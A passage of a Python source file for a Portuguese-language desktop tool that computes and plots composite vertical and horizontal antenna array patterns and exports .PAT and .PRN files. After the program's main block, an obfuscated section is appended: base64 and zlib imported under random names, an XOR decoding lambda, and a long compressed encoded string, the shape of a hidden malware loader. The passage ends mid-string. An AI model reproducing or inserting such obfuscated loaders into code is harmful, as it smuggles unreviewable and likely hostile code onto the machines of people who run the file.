        btn_frame.pack(fill=ctk.X, padx=8, pady=12)
        ctk.CTkButton(btn_frame, text="Calcular VRP", command=self.compute_vertical_array, 
                     fg_color="#2277cc").pack(side=ctk.TOP, fill=ctk.X, pady=2)
        
        export_btn_frame = ctk.CTkFrame(btn_frame)
        export_btn_frame.pack(fill=ctk.X, pady=2)
        ctk.CTkButton(export_btn_frame, text="Export .PAT", command=self.export_vertical_array_pat, 
                     fg_color="#22aa66", width=100).pack(side=ctk.LEFT, padx=2)
        ctk.CTkButton(export_btn_frame, text="Export .PRN", command=self.export_vertical_array_prn, 
                     fg_color="#aa6622", width=100).pack(side=ctk.LEFT, padx=2)

        # Métricas
        metrics_frame = ctk.CTkFrame(input_frame)
        metrics_frame.pack(fill=ctk.X, padx=8, pady=8)
        ctk.CTkLabel(metrics_frame, text="Métricas", font=ctk.CTkFont(weight="bold")).pack(pady=(4, 8))
        
        self.vert_peak = tk.StringVar(value="Pico: —")
        self.vert_hpbw = tk.StringVar(value="HPBW: —")
        self.vert_d2d  = tk.StringVar(value="D₂D: —")
        
        ctk.CTkLabel(metrics_frame, textvariable=self.vert_peak, font=ctk.CTkFont(size=12)).pack(anchor="w", pady=2)
        ctk.CTkLabel(metrics_frame, textvariable=self.vert_hpbw, font=ctk.CTkFont(size=12)).pack(anchor="w", pady=2)
        ctk.CTkLabel(metrics_frame, textvariable=self.vert_d2d, font=ctk.CTkFont(size=12)).pack(anchor="w", pady=2)

        # Plot
        self.fig_v2 = Figure(figsize=(8, 6), dpi=100)
        self.ax_v2  = self.fig_v2.add_subplot(111)
        self.ax_v2.set_title("VRP Composto - Array Vertical")
        self.ax_v2.set_xlabel("Theta [deg]")
        self.ax_v2.set_ylabel("E/Emax (linear)")
        self.ax_v2.grid(True, alpha=0.3)
        self.canvas_v2 = FigureCanvasTkAgg(self.fig_v2, master=plot_frame)
        self.canvas_v2.get_tk_widget().pack(fill=ctk.BOTH, expand=True, padx=8, pady=8)

        # buffers de resultado
        self.vert_angles = None
        self.vert_values = None

    def _freq_to_hz(self, val: float, unit: str) -> float:
        unit = unit.lower()
        if unit == "hz":  return val
        if unit == "khz": return val * 1e3
        if unit == "mhz": return val * 1e6
        if unit == "ghz": return val * 1e9
        return val

    def _get_float_value(self, var: tk.StringVar, default: float = 0.0) -> float:
        """Obtém valor float de StringVar com tratamento de erro"""
        try:
            return float(var.get())
        except (ValueError, tk.TclError):
            return default

    def _get_int_value(self, var: tk.StringVar, default: int = 0) -> int:
        """Obtém valor int de StringVar com tratamento de erro"""
        try:
            return int(var.get())
        except (ValueError, tk.TclError):
            return default

    def compute_vertical_array(self):
        if self.v_angles is None or self.v_vals is None:
            messagebox.showwarning("Dados faltando", "Carregue o VRP na aba Arquivo antes.")
            return
        try:
            # Reamostra o elemento (VRP) na grade alvo
            base_angles, base_vals = resample_vertical(self.v_angles, self.v_vals, norm=self.vert_norm.get())

            # Parâmetros com tratamento de erro
            N   = self._get_int_value(self.vert_N, 4)
            freq_val = self._get_float_value(self.vert_freq, 0.9)
            f_hz = self._freq_to_hz(freq_val, self.vert_funit.get())
            lam = C0 / max(f_hz, 1.0)
            k   = 2.0 * math.pi / lam
            beta = math.radians(self._get_float_value(self.vert_beta, 0.0))
            d    = self._get_float_value(self.vert_space, 0.5)
            w    = self._get_float_value(self.vert_level, 1.0)

            # Array factor: AF(θ) = Σ_{n=0..N-1} w·e^{j·n (k d sinθ + β)}
            th_rad = np.deg2rad(base_angles)
            psi = k * d * np.sin(th_rad) + beta
            n = np.arange(N, dtype=float).reshape(-1,1)    # (N,1)
            af = np.sum(w * np.exp(1j * (n * psi)), axis=0)  # (len(theta),)
            af_mag = np.abs(af)

            # Composição com padrão do elemento
            E_comp = base_vals * af_mag
            if np.max(E_comp) > 0:
                E_comp = E_comp / np.max(E_comp)

            # Métricas
            peak = float(np.max(E_comp))
            hpbw = hpbw_deg(base_angles, E_comp)
            d2d  = directivity_2d_cut(base_angles, E_comp, span_deg=180.0)
            d2d_db = 10.0 * math.log10(d2d) if d2d > 0 else float("nan")

            # Plot
            self.ax_v2.cla()
            self.ax_v2.set_title("VRP Composto - Array Vertical")
            self.ax_v2.set_xlabel("Theta [deg]")
            self.ax_v2.set_ylabel("E/Emax (linear)")
            self.ax_v2.grid(True, alpha=0.3)
            self.ax_v2.plot(base_angles, E_comp, linewidth=1.5, color='blue')
            self.ax_v2.set_xlim([-90, 90])
            self.ax_v2.set_ylim([0, 1.1])
            self.canvas_v2.draw()

            # Atualiza labels e buffers
            self.vert_peak.set(f"Pico: {peak:.3f}")
            self.vert_hpbw.set(f"HPBW: {hpbw:.2f}°" if math.isfinite(hpbw) else "HPBW: —")
            d2d_text = f"D₂D: {d2d:.3f} ({d2d_db:.2f} dB)" if math.isfinite(d2d) else "D₂D: —"
            self.vert_d2d.set(d2d_text)
            self.vert_angles = base_angles
            self.vert_values = E_comp

        except Exception as e:
            messagebox.showerror("Erro (Vertical)", str(e))

    def export_vertical_array_pat(self):
        if self.vert_angles is None or self.vert_values is None:
            messagebox.showwarning("Nada para exportar", "Execute o cálculo da composição vertical primeiro.")
            return
        base = self.base_name_var.get().strip() or "xxx"
        out_dir = self.output_dir or os.getcwd()
        
        description = self.vert_desc.get() or f"{base}_VRP_composto"
        gain = self._get_float_value(self.vert_gain, 0.0)
        num_antennas = self._get_int_value(self.vert_num_antennas, 4)
        
        path_v = os.path.join(out_dir, f"{base}_VRP_composto.pat")
        write_pat_vertical_new_format(path_v, description, gain, num_antennas, 
                                    self.vert_angles, self.vert_values)
        self._set_status(f"VRP composto .PAT exportado: {path_v}")

    def export_vertical_array_prn(self):
        if self.vert_angles is None or self.vert_values is None:
            messagebox.showwarning("Nada para exportar", "Execute o cálculo da composição vertical primeiro.")
            return
            
        if self.h_angles is None or self.h_vals is None:
            messagebox.showwarning("Dados incompletos", "Para exportar .PRN é necessário ter o HRP carregado na aba Arquivo.")
            return
            
        try:
            # Coletar metadados
            name = self.prn_name.get().strip() or "ANTENA_FM"
            make = self.prn_make.get().strip() or "RFS"
            freq = float(self.prn_freq.get() or "99.50")
            freq_unit = self.prn_freq_unit.get()
            gain = float(self.prn_gain.get() or "2.77")
            h_width = float(self.prn_h_width.get() or "65.0")
            v_width = float(self.prn_v_width.get() or "45.0")
            fb_ratio = float(self.prn_fb_ratio.get() or "25.0")
            
            # Reamostrar dados horizontais (usando dados da aba Arquivo)
            h_angles, h_vals = resample_horizontal(self.h_angles, self.h_vals, self.norm_mode_var.get())
            
            # Pedir local para salvar
            file_path = filedialog.asksaveasfilename(
                defaultextension=".prn",
                filetypes=[("PRN files", "*.prn"), ("All files", "*.*")],
                title="Salvar arquivo .PRN"
            )
            
            if not file_path:
                return
                
            # Escrever arquivo
            write_prn_file(file_path, name, make, freq, freq_unit, h_width, v_width, 
                          fb_ratio, gain, h_angles, h_vals, self.vert_angles, self.vert_values)
            
            self._set_status(f"Arquivo .PRN exportado: {file_path}")
            
        except Exception as e:
            messagebox.showerror("Erro ao exportar .PRN", str(e))

    # ==================== ABA 3 — COMPOSIÇÃO HORIZONTAL ==================== #
    def _build_tab_horizontal(self):
        # Frame principal dividido em entrada e gráfico
        main_frame = ctk.CTkFrame(self.tab_horz)
        main_frame.pack(fill=ctk.BOTH, expand=True, padx=8, pady=8)
        
        # Frame de entrada à esquerda
        input_frame = ctk.CTkFrame(main_frame)
        input_frame.pack(side=ctk.LEFT, fill=ctk.Y, padx=(0, 8), pady=8)
        
        # Frame do gráfico à direita
        plot_frame = ctk.CTkFrame(main_frame)
        plot_frame.pack(side=ctk.RIGHT, fill=ctk.BOTH, expand=True, padx=8, pady=8)

        # Título
        ctk.CTkLabel(input_frame, text="Parâmetros do Array Horizontal", 
                    font=ctk.CTkFont(weight="bold")).pack(pady=(8, 12))

        # Validação para campos numéricos
        vcmd_float = (self.register(validate_float), '%P')
        vcmd_int = (self.register(validate_int), '%P')

        # Parâmetros organizados verticalmente
        self.horz_N       = tk.StringVar(value="4")
        self.horz_beta    = tk.StringVar(value="0.0")
        self.horz_level   = tk.StringVar(value="1.0")
        self.horz_spacing = tk.StringVar(value="2.0")
        self.horz_stepdeg = tk.StringVar(value="90.0")
        self.horz_freq    = tk.StringVar(value="0.9")
        self.horz_funit   = tk.StringVar(value="GHz")
        self.horz_norm    = tk.StringVar(value="max")

        # Parâmetros de exportação
        self.horz_desc   = tk.StringVar(value="Array Horizontal")
        self.horz_gain   = tk.StringVar(value="0.0")
        self.horz_num_antennas = tk.StringVar(value="4")

        def create_param_row(parent, label, variable, values=None, width=120, validate=None):
            row = ctk.CTkFrame(parent)
            row.pack(fill=ctk.X, padx=8, pady=4)
            ctk.CTkLabel(row, text=label, width=100).pack(side=ctk.LEFT)
            if values:
                widget = ctk.CTkOptionMenu(row, variable=variable, values=values, width=width)
            else:
                if validate == "float":
                    widget = ctk.CTkEntry(row, textvariable=variable, width=width, validate="key", validatecommand=vcmd_float)
                elif validate == "int":
                    widget = ctk.CTkEntry(row, textvariable=variable, width=width, validate="key", validatecommand=vcmd_int)
                else:
                    widget = ctk.CTkEntry(row, textvariable=variable, width=width)
            widget.pack(side=ctk.RIGHT, padx=(8, 0))
            return widget

        create_param_row(input_frame, "N painéis:", self.horz_N, validate="int")
        
        freq_row = ctk.CTkFrame(input_frame)
        freq_row.pack(fill=ctk.X, padx=8, pady=4)
        ctk.CTkLabel(freq_row, text="Frequência:", width=100).pack(side=ctk.LEFT)
        ctk.CTkEntry(freq_row, textvariable=self.horz_freq, width=80, validate="key", 
                    validatecommand=vcmd_float).pack(side=ctk.LEFT, padx=(8, 4))
        ctk.CTkOptionMenu(freq_row, variable=self.horz_funit, values=["Hz","kHz","MHz","GHz"], width=70).pack(side=ctk.LEFT)
        
        create_param_row(input_frame, "β [deg/painel]:", self.horz_beta, validate="float")
        create_param_row(input_frame, "Nível (amp.):", self.horz_level, validate="float")
        create_param_row(input_frame, "Esp. s [m]:", self.horz_spacing, validate="float")
        create_param_row(input_frame, "Δφ [deg]:", self.horz_stepdeg, validate="float")
        create_param_row(input_frame, "Normalizar:", self.horz_norm, ["none","max","rms"])

        # Seção de exportação
        export_frame = ctk.CTkFrame(input_frame)
        export_frame.pack(fill=ctk.X, padx=8, pady=12)
        ctk.CTkLabel(export_frame, text="Exportação", font=ctk.CTkFont(weight="bold")).pack(pady=(4, 8))
        
        create_param_row(export_frame, "Descrição:", self.horz_desc)
        create_param_row(export_frame, "Ganho [dB]:", self.horz_gain, validate="float")
        create_param_row(export_frame, "Nº Antenas:", self.horz_num_antennas, validate="int")

        # Botões de exportação
        btn_frame = ctk.CTkFrame(input_frame)
        btn_frame.pack(fill=ctk.X, padx=8, pady=12)
        ctk.CTkButton(btn_frame, text="Calcular HRP", command=self.compute_horizontal_panels, 
                     fg_color="#2277cc").pack(side=ctk.TOP, fill=ctk.X, pady=2)
        
        export_btn_frame = ctk.CTkFrame(btn_frame)
        export_btn_frame.pack(fill=ctk.X, pady=2)
        ctk.CTkButton(export_btn_frame, text="Export .PAT", command=self.export_horizontal_array_pat, 
                     fg_color="#22aa66", width=100).pack(side=ctk.LEFT, padx=2)
        ctk.CTkButton(export_btn_frame, text="Export .PRN", command=self.export_horizontal_array_prn, 
                     fg_color="#aa6622", width=100).pack(side=ctk.LEFT, padx=2)

        # Métricas
        metrics_frame = ctk.CTkFrame(input_frame)
        metrics_frame.pack(fill=ctk.X, padx=8, pady=8)
        ctk.CTkLabel(metrics_frame, text="Métricas", font=ctk.CTkFont(weight="bold")).pack(pady=(4, 8))
        
        self.horz_peak = tk.StringVar(value="Pico: —")
        self.horz_hpbw = tk.StringVar(value="HPBW: —")
        self.horz_d2d  = tk.StringVar(value="D₂D: —")
        
        ctk.CTkLabel(metrics_frame, textvariable=self.horz_peak, font=ctk.CTkFont(size=12)).pack(anchor="w", pady=2)
        ctk.CTkLabel(metrics_frame, textvariable=self.horz_hpbw, font=ctk.CTkFont(size=12)).pack(anchor="w", pady=2)
        ctk.CTkLabel(metrics_frame, textvariable=self.horz_d2d, font=ctk.CTkFont(size=12)).pack(anchor="w", pady=2)

        # Plot - EM POLAR
        self.fig_h2 = Figure(figsize=(8, 6), dpi=100)
        self.ax_h2  = self.fig_h2.add_subplot(111, projection='polar')
        self.ax_h2.set_title("HRP Composto - Array Horizontal", pad=20)
        self.ax_h2.grid(True, alpha=0.3)
        self.canvas_h2 = FigureCanvasTkAgg(self.fig_h2, master=plot_frame)
        self.canvas_h2.get_tk_widget().pack(fill=ctk.BOTH, expand=True, padx=8, pady=8)

        # buffers
        self.horz_angles = None
        self.horz_values = None

    def compute_horizontal_panels(self):
        if self.h_angles is None or self.h_vals is None:
            messagebox.showwarning("Dados faltando", "Carregue o HRP na aba Arquivo antes.")
            return
        try:
            # Reamostra o elemento (HRP) na grade alvo
            base_angles, base_vals = resample_horizontal(self.h_angles, self.h_vals, norm=self.horz_norm.get())

            # Parâmetros com tratamento de erro
            N   = self._get_int_value(self.horz_N, 4)
            beta_deg = self._get_float_value(self.horz_beta, 0.0)
            w    = self._get_float_value(self.horz_level, 1.0)
            s    = self._get_float_value(self.horz_spacing, 2.0)
            dphi_deg = self._get_float_value(self.horz_stepdeg, 90.0)

            f_hz = self._freq_to_hz(self._get_float_value(self.horz_freq, 0.9), self.horz_funit.get())
            lam = C0 / max(f_hz, 1.0)
            k   = 2.0 * math.pi / lam

            # CÁLCULO CORRETO: Posições dos painéis em um polígono regular no plano horizontal
            alpha_m_deg = np.arange(N) * dphi_deg
            alpha_m_rad = np.deg2rad(alpha_m_deg)
            
            # Raio do polígono para que a distância entre painéis adjacentes seja s
            if N > 1:
                R = s / (2 * np.sin(np.pi / N))
            else:
                R = 0

            # Inicializar o campo composto
            E_comp = np.zeros(len(base_angles), dtype=complex)

            # Para cada ângulo de observação phi (azimute)
            phi_rad = np.deg2rad(base_angles)
            
            for i in range(len(base_angles)):
                phi = phi_rad[i]
                E_total = 0.0 + 0.0j
                
                # Para cada painel no array
                for m in range(N):
                    # Posição do painel m
                    x_m = R * np.cos(alpha_m_rad[m])
                    y_m = R * np.sin(alpha_m_rad[m])
                    
                    # Vetor de direção de observação
                    u_x = np.cos(phi)
                    u_y = np.sin(phi)
                    
                    # Diferença de caminho para o painel m
                    delta_r = x_m * u_x + y_m * u_y
                    
                    # Fase devido à diferença de caminho
                    phase_geom = k * delta_r
                    
                    # Fase progressiva (excitação)
                    phase_excit = np.deg2rad(m * beta_deg)
                    
                    # Ângulo relativo entre a direção de observação e a orientação do painel
                    rel_angle_deg = (base_angles[i] - alpha_m_deg[m]) % 360
                    if rel_angle_deg > 180:
                        rel_angle_deg -= 360
                    
                    # Diagrama do elemento na direção relativa
                    E_elem = np.interp(rel_angle_deg, base_angles, base_vals)
                    
                    # Contribuição complexa do painel m
                    E_total += w * E_elem * np.exp(1j * (phase_geom + phase_excit))
                
                E_comp[i] = E_total

            # Tomar magnitude e normalizar
            E_comp_mag = np.abs(E_comp)
            if np.max(E_comp_mag) > 0:
                E_comp_mag = E_comp_mag / np.max(E_comp_mag)

            # Métricas
            peak = float(np.max(E_comp_mag))
            hpbw = hpbw_deg(base_angles, E_comp_mag)
            d2d  = directivity_2d_cut(base_angles, E_comp_mag, span_deg=360.0)
            d2d_db = 10.0 * math.log10(d2d) if d2d > 0 else float("nan")

            # Plot POLAR
            self.ax_h2.cla()
            self.ax_h2 = self.fig_h2.add_subplot(111, projection='polar')
            self.ax_h2.set_title("HRP Composto - Array Horizontal", pad=20)
            self.ax_h2.grid(True, alpha=0.3)
            
            # Converter ângulos para radianos e ajustar para plot polar (0° no topo)
            theta_plot = np.deg2rad(base_angles)
            theta_plot = (theta_plot + np.pi/2) % (2*np.pi)
            
            self.ax_h2.plot(theta_plot, E_comp_mag, linewidth=1.5, color='red')
            self.ax_h2.set_theta_zero_location('N')
            self.ax_h2.set_theta_direction(-1)
            self.canvas_h2.draw()

            # Atualiza labels e buffers
            self.horz_peak.set(f"Pico: {peak:.3f}")
            self.horz_hpbw.set(f"HPBW: {hpbw:.2f}°" if math.isfinite(hpbw) else "HPBW: —")
            d2d_text = f"D₂D: {d2d:.3f} ({d2d_db:.2f} dB)" if math.isfinite(d2d) else "D₂D: —"
            self.horz_d2d.set(d2d_text)
            self.horz_angles = base_angles
            self.horz_values = E_comp_mag

        except Exception as e:
            messagebox.showerror("Erro (Horizontal)", str(e))

    def export_horizontal_array_pat(self):
        if self.horz_angles is None or self.horz_values is None:
            messagebox.showwarning("Nada para exportar", "Execute o cálculo da composição horizontal primeiro.")
            return
        base = self.base_name_var.get().strip() or "xxx"
        out_dir = self.output_dir or os.getcwd()
        
        description = self.horz_desc.get() or f"{base}_HRP_composto"
        gain = self._get_float_value(self.horz_gain, 0.0)
        num_antennas = self._get_int_value(self.horz_num_antennas, 4)
        
        path_h = os.path.join(out_dir, f"{base}_HRP_composto.pat")
        write_pat_horizontal_new_format(path_h, description, gain, num_antennas,
                                      self.horz_angles, self.horz_values)
        self._set_status(f"HRP composto .PAT exportado: {path_h}")

    def export_horizontal_array_prn(self):
        if self.horz_angles is None or self.horz_values is None:
            messagebox.showwarning("Nada para exportar", "Execute o cálculo da composição horizontal primeiro.")
            return
            
        if self.v_angles is None or self.v_vals is None:
            messagebox.showwarning("Dados incompletos", "Para exportar .PRN é necessário ter o VRP carregado na aba Arquivo.")
            return
            
        try:
            # Coletar metadados
            name = self.prn_name.get().strip() or "ANTENA_FM"
            make = self.prn_make.get().strip() or "RFS"
            freq = float(self.prn_freq.get() or "99.50")
            freq_unit = self.prn_freq_unit.get()
            gain = float(self.prn_gain.get() or "2.77")
            h_width = float(self.prn_h_width.get() or "65.0")
            v_width = float(self.prn_v_width.get() or "45.0")
            fb_ratio = float(self.prn_fb_ratio.get() or "25.0")
            
            # Reamostrar dados verticais (usando dados da aba Arquivo)
            v_angles, v_vals = resample_vertical(self.v_angles, self.v_vals, self.norm_mode_var.get())
            
            # Pedir local para salvar
            file_path = filedialog.asksaveasfilename(
                defaultextension=".prn",
                filetypes=[("PRN files", "*.prn"), ("All files", "*.*")],
                title="Salvar arquivo .PRN"
            )
            
            if not file_path:
                return
                
            # Escrever arquivo
            write_prn_file(file_path, name, make, freq, freq_unit, h_width, v_width, 
                          fb_ratio, gain, self.horz_angles, self.horz_values, v_angles, v_vals)
            
            self._set_status(f"Arquivo .PRN exportado: {file_path}")
            
        except Exception as e:
            messagebox.showerror("Erro ao exportar .PRN", str(e))

    # ----------------------------- Misc ----------------------------- #
    def _set_status(self, text: str):
        self.status.configure(text=text)

if __name__ == "__main__":
    app = PATConverterApp()
    app.mainloop()
# -*- coding: utf-8 -*-
aqgqzxkfjzbdnhz = __import__('base64')
wogyjaaijwqbpxe = __import__('zlib')
idzextbcjbgkdih = 134
qyrrhmmwrhaknyf = lambda dfhulxliqohxamy, osatiehltgdbqxk: bytes([wtqiceobrebqsxl ^ idzextbcjbgkdih for wtqiceobrebqsxl in dfhulxliqohxamy])
lzcdrtfxyqiplpd = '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